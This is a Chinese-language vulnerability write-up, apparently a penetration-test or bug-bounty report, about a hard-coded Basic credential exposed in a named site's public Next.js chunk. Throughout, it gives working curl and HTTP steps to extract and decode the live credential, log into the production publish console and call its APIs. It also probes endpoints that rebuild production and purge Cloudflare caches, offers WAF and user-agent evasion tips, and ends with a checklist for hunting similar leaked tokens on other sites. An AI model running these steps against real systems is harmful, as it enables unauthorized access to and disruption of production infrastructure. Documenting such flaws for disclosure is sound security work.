# ReloadHero 生产发布控制台硬编码 Basic 凭据（RLH:RLH）

## 结论

`https://www.reloadhero.com/publish/` 是一个受 HTTP Basic 保护的生产发布控制台，凭据被明文硬编码进公开的前端 chunk：

```js
// /_next/static/chunks/pages/publish-<hash>.js
var f = "Basic UkxIOlJMSA==";   // base64 → RLH:RLH
```

拿到该串即等于拿到 production 级发布权限：可读生产部署信息、触发全站重建、清空 Cloudflare 全 zone 缓存、按 URL 重生成页面。

## 前置条件

- 能匿名访问站点与 `/_next/*` 静态资源（无需任何账号 / Cookie / Token）。
- 目标前置有 CDN/WAF 时建议带浏览器 UA；本机有系统代理时用 `--noproxy '*'` 直连，避免 502/超时误判。
- chunk 文件名带 hash，改版会变。定位方法：访问 `/publish/`（会 401），或取 `/_next/static/<buildId>/_buildManifest.js`，在里面找 `/publish` 对应的 `chunks/pages/publish-*.js`。

## 复现步骤

### 1. 从公开 JS 取凭据

```bash
B=https://www.reloadhero.com
curl -sk "$B/_next/static/chunks/pages/publish-b69fd3efa8b5d4cb.js" -o publish.js
grep -oE 'Basic [A-Za-z0-9+/=]+' publish.js      # → Basic UkxIOlJMSA==
echo -n 'UkxIOlJMSA==' | base64 -d; echo          # → RLH:RLH
```

判据：chunk 返回 200，`grep 'Basic '` 命中 `var f="Basic UkxIOlJMSA=="`，base64 解码得到 `user:pass` 形式的 `RLH:RLH`。

### 2. 确认存在受保护的管理控制台（阴性对照）

```http
GET /publish/ HTTP/1.1
Host: www.reloadhero.com
```

```http
HTTP/2 401
www-authenticate: Basic realm="ReloadHero publish"
```

### 3. 用硬编码凭据登录（admin 级发布会话）

```bash
curl -sk -u RLH:RLH "$B/publish/"
```

判据：HTTP/2 200，页面 `__NEXT_DATA__` 中出现：

```json
{"authorised":true,"stage":{"key":"production", ...}}
```

`authorised:true` + `stage.key=production` 即证明该凭据在生产环境生效。

### 4. 管理 API 对照验证（读）

```http
GET /api/publish/status/ HTTP/1.1
Host: www.reloadhero.com
Authorization: Basic UkxIOlJMSA==
```

```json
{"running":false,"deployment":{"id":"dpl_6beFt7Nibmb76uyxRrN7mjWdkCDU","name":"reloadhero-frontend",
 "url":"reloadhero-frontend-...","state":"ERROR","target":"production","inspectorUrl":"https://<平台>/..."}}
```

不带该头 → `401 {"error":"Unauthorised"}`。

> 证据里的平台域名串在原始材料中被脱敏成 `vecommand execution validationl`；由 `dpl_` 前缀 + `inspectorUrl` 形态判定为 Vercel 部署（inspector 链接指向平台函数/项目详情页）。

### 5. 业务层管理接口

```http
POST /api/publish/translations/ HTTP/1.1
Host: www.reloadhero.com
Authorization: Basic UkxIOlJMSA==
Content-Type: application/json

{"url":"https://www.reloadhero.com/en/"}
```

```json
{"url":"https://www.reloadhero.com/en/","urls":["https://www.reloadhero.com/en/",".../de/",".../fr/", ...]}
```

不带凭据 → `401 {"error":"Unauthorised"}`。返回全 locale 清单 = 凭据已穿透到业务层，不只是静态页门禁。

### 6. 危险端点存在性（只探方法，不真发）

publish 页面的按钮分别是 **Rebuild Production / Purge Cloudflare / Revalidate URLs**，对应：

```bash
for p in deploy purge revalidate; do
  curl -sk -o /dev/null -D - -X OPTIONS -H 'Authorization: Basic UkxIOlJMSA==' "$B/api/publish/$p/"
done
# 均 405，allow: POST  → 端点存在且被同一鉴权层保护
```

| 端点 | 方法 | 生产影响 |
|---|---|---|
| `/api/publish/status/` | GET | 只读，泄露部署 ID / 项目名 / inspector 链接 |
| `/api/publish/translations/` | POST | 只读，返回全 locale URL 清单 |
| `/api/publish/deploy/` | POST | 触发生产全站重建（可中断/拖慢站点） |
| `/api/publish/purge/` | POST | 清空 Cloudflare 全 zone 缓存（回源放大、性能衰减） |
| `/api/publish/revalidate/` | POST | 按 URL 重生成页面 |

取证顺序：先 2/3/4 只读拿实证，`deploy|purge|revalidate` 只做 OPTIONS 方法探测，不实际触发。

## 失败时的常见原因

- **chunk 404**：hash 随发版变化，去 `_buildManifest.js` 重新定位 `chunks/pages/publish-*.js`。
- **401 依旧**：确认 `Authorization` 值没有多空格/少 `Basic ` 前缀；base64 必须整串替换，不能只填 `RLH:RLH` 明文。
- **502/超时/403**：本机系统代理导致出口异常 → `--noproxy '*'`；WAF 拦默认 UA → 补 `-A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...'`。
- **默认口令全部 401**：这条不是弱口令题。已实测 `admin/admin`、`admin/123456`、`admin/password`、`admin/admin123`、`reloadhero/reloadhero`、`publish/publish`、`admin/reloadhero` 七组全部 401 —— 唯一入口是 JS 里的硬编码串，别在字典上耗时间。

## 通用化要点（同类目标迁移）

1. Next.js 站点先扒 `_buildManifest.js` → 枚举全部 `chunks/pages/*.js`，对每个 chunk `grep -E 'Basic [A-Za-z0-9+/=]{8,}|Bearer [A-Za-z0-9._-]{20,}'`。
2. 发现 Basic 串立刻 base64 解码；同时去找同名的 `/publish/`、`/admin/`、`/dashboard/`、`/internal/` 路径做 401/200 对照。
3. 只读端点（status/translations/config）先拿实证，破坏性端点只做方法探测。